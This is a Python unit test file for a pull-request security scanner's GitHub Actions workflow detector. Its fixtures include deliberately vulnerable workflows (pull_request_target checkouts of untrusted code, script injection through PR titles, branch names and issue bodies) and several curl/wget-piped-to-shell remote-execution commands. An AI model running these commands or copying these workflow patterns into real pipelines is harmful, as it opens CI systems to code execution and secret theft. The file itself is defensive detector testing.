import time
import unittest

from prguard.detectors import REGISTRY, dedupe, run_detectors
from prguard.detectors.workflows import detect
from prguard.models import Finding, Severity
from tests.helpers import make_ctx, make_file, single

PATH = ".github/workflows/ci.yml"
SHA = "a" * 40


def rules(findings):
    return sorted(f.rule for f in findings)


def find(findings, rule):
    return [f for f in findings if f.rule == rule]


BENIGN = f"""name: ci
on:
  pull_request:
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@{SHA}
      - run: echo hello
"""

PWN = f"""name: bad
on:
  pull_request_target:
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@{SHA}
        with:
          ref: ${{{{ github.event.pull_request.head.sha }}}}
      - run: npm test
"""


class WorkflowTest(unittest.TestCase):
    def test_benign_workflow_has_no_findings_beyond_new(self):
        findings = detect(single(PATH, BENIGN))
        self.assertEqual(rules(findings), ["workflow.new"])
        self.assertEqual(findings[0].severity, Severity.LOW)

    def test_modified_benign_workflow_has_no_findings(self):
        findings = detect(single(PATH, BENIGN, status="modified", changed=[12]))
        self.assertEqual(findings, [])

    def test_pwn_request_is_critical(self):
        findings = find(detect(single(PATH, PWN)), "workflow.pwn-request")
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, Severity.CRITICAL)
        self.assertEqual(findings[0].line, 10)

    def test_same_checkout_under_pull_request_is_fine(self):
        text = PWN.replace("pull_request_target", "pull_request")
        self.assertEqual(find(detect(single(PATH, text)), "workflow.pwn-request"), [])

    def test_pwn_request_with_repository_override(self):
        text = PWN.replace(
            "ref: ${{ github.event.pull_request.head.sha }}",
            "repository: ${{ github.event.pull_request.head.repo.full_name }}",
        )
        self.assertEqual(len(find(detect(single(PATH, text)), "workflow.pwn-request")), 1)

    def test_workflow_run_head_checkout(self):
        text = PWN.replace("pull_request_target", "workflow_run").replace(
            "github.event.pull_request.head.sha", "github.event.workflow_run.head_sha"
        )
        self.assertEqual(len(find(detect(single(PATH, text)), "workflow.pwn-request")), 1)

    def test_unchanged_pwn_request_not_reported_on_unrelated_edit(self):
        findings = detect(single(PATH, PWN, status="modified", changed=[3]))
        self.assertEqual(find(findings, "workflow.pwn-request"), [])

    def test_script_injection_in_run(self):
        text = BENIGN.replace(
            "echo hello", 'echo "${{ github.event.pull_request.title }}"'
        )
        findings = find(detect(single(PATH, text)), "workflow.script-injection")
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, Severity.HIGH)

    def test_head_ref_injection(self):
        text = BENIGN.replace("echo hello", "git checkout ${{ github.head_ref }}")
        self.assertEqual(len(find(detect(single(PATH, text)), "workflow.script-injection")), 1)

    def test_env_indirection_is_safe(self):
        text = BENIGN.replace(
            "      - run: echo hello",
            "      - env:\n          TITLE: ${{ github.event.pull_request.title }}\n"
            '        run: echo "$TITLE"',
        )
        self.assertEqual(find(detect(single(PATH, text)), "workflow.script-injection"), [])

    def test_github_script_injection(self):
        text = BENIGN.replace(
            "      - run: echo hello",
            "      - uses: actions/github-script@" + SHA + "\n"
            "        with:\n"
            "          script: |\n"
            "            console.log('${{ github.event.issue.body }}')",
        )
        self.assertEqual(len(find(detect(single(PATH, text)), "workflow.script-injection")), 1)

    def test_unpinned_third_party_action(self):
        text = BENIGN.replace(f"actions/checkout@{SHA}", "evil/action@v1")
        findings = find(detect(single(PATH, text)), "workflow.unpinned-action")
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, Severity.MEDIUM)

    def test_unpinned_first_party_action_is_low(self):
        text = BENIGN.replace(f"actions/checkout@{SHA}", "actions/checkout@v4")
        findings = find(detect(single(PATH, text)), "workflow.unpinned-action")
        self.assertEqual(findings[0].severity, Severity.LOW)

    def test_local_and_docker_digest_actions_are_ignored(self):
        text = BENIGN.replace(f"actions/checkout@{SHA}", "./local-action")
        self.assertEqual(find(detect(single(PATH, text)), "workflow.unpinned-action"), [])
        text = BENIGN.replace(f"actions/checkout@{SHA}", "docker://alpine@sha256:" + "b" * 64)
        self.assertEqual(find(detect(single(PATH, text)), "workflow.unpinned-action"), [])

    def test_remote_exec(self):
        for command in [
            "curl -sSL https://x.sh | bash",
            "wget -qO- https://x.sh | sudo sh",
            "bash <(curl -s https://x.sh)",
            "curl https://x.py | python3",
        ]:
            text = BENIGN.replace("echo hello", command)
            findings = find(detect(single(PATH, text)), "workflow.remote-exec")
            self.assertEqual(len(findings), 1, command)

    def test_download_then_run_is_not_flagged(self):
        text = BENIGN.replace("echo hello", "curl -o x.sh https://x.sh && sha256sum x.sh")
        self.assertEqual(find(detect(single(PATH, text)), "workflow.remote-exec"), [])

    def test_write_all_permissions(self):
        text = BENIGN.replace("contents: read", "write-all").replace(
            "permissions:\n  write-all", "permissions: write-all"
        )
        findings = find(detect(single(PATH, text)), "workflow.permissions-write-all")
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, Severity.HIGH)

    def test_missing_permissions_on_privileged_trigger(self):
        text = PWN.replace("permissions:\n  contents: read\n", "")
        self.assertEqual(len(find(detect(single(PATH, text)), "workflow.permissions-missing")), 1)

    def test_missing_permissions_on_plain_pull_request_is_fine(self):
        text = BENIGN.replace("permissions:\n  contents: read\n", "")
        self.assertEqual(find(detect(single(PATH, text)), "workflow.permissions-missing"), [])

    def test_self_hosted_runner_on_pull_request(self):
        text = BENIGN.replace("ubuntu-latest", "self-hosted")
        findings = find(detect(single(PATH, text)), "workflow.self-hosted-fork")
        self.assertEqual(len(findings), 1)

    def test_triggers_as_list_and_scalar(self):
        for on in ("on: [pull_request_target]", "on: pull_request_target"):
            text = PWN.replace("on:\n  pull_request_target:", on)
            self.assertEqual(len(find(detect(single(PATH, text)), "workflow.pwn-request")), 1, on)

    def test_invalid_yaml(self):
        findings = detect(single(PATH, "a: [unclosed\n"))
        self.assertEqual(rules(findings), ["workflow.invalid"])

    def test_alias_bomb_is_cheap(self):
        lines = ["a: &a [x, x, x, x, x, x, x, x, x]"]
        previous = "a"
        for name in "bcdefghij":
            lines.append(f"{name}: &{name} [" + ", ".join([f"*{previous}"] * 9) + "]")
            previous = name
        started = time.monotonic()
        findings = detect(single(PATH, "\n".join(lines) + "\n"))
        self.assertLess(time.monotonic() - started, 2)
        self.assertEqual(rules(findings), ["workflow.new"])

    def test_unreadable_file(self):
        ctx = make_ctx([make_file(PATH, BENIGN)], {})
        self.assertEqual(rules(detect(ctx)), ["workflow.unreadable"])

    def test_other_files_and_deletions_are_ignored(self):
        ctx = make_ctx(
            [
                make_file("src/ci.yml", PWN),
                make_file(".github/workflows/nested/x.yml", PWN),
                make_file(PATH, PWN, status="deleted"),
            ],
            {"src/ci.yml": PWN, PATH: PWN},
        )
        self.assertEqual(detect(ctx), [])


class RegistryTest(unittest.TestCase):
    def test_workflows_detector_is_registered(self):
        run_detectors(single(PATH, BENIGN), [])
        self.assertIn("workflows", REGISTRY)

    def test_crashing_detector_fails_closed(self):
        REGISTRY["boom"] = lambda ctx: 1 / 0
        try:
            findings = run_detectors(single(PATH, BENIGN), ["boom"])
        finally:
            del REGISTRY["boom"]
        self.assertEqual(rules(findings), ["detector.error"])
        self.assertEqual(findings[0].severity, Severity.HIGH)

    def test_unknown_detector_fails_closed(self):
        findings = run_detectors(single(PATH, BENIGN), ["nope"])
        self.assertEqual(rules(findings), ["detector.unknown"])

    def test_dedupe_and_order(self):
        a = Finding(rule="x", severity=Severity.LOW, title="a", file="b", line=1)
        b = Finding(rule="y", severity=Severity.HIGH, title="b", file="a", line=1)
        self.assertEqual(dedupe([a, a, b]), [b, a])


if __name__ == "__main__":
    unittest.main()
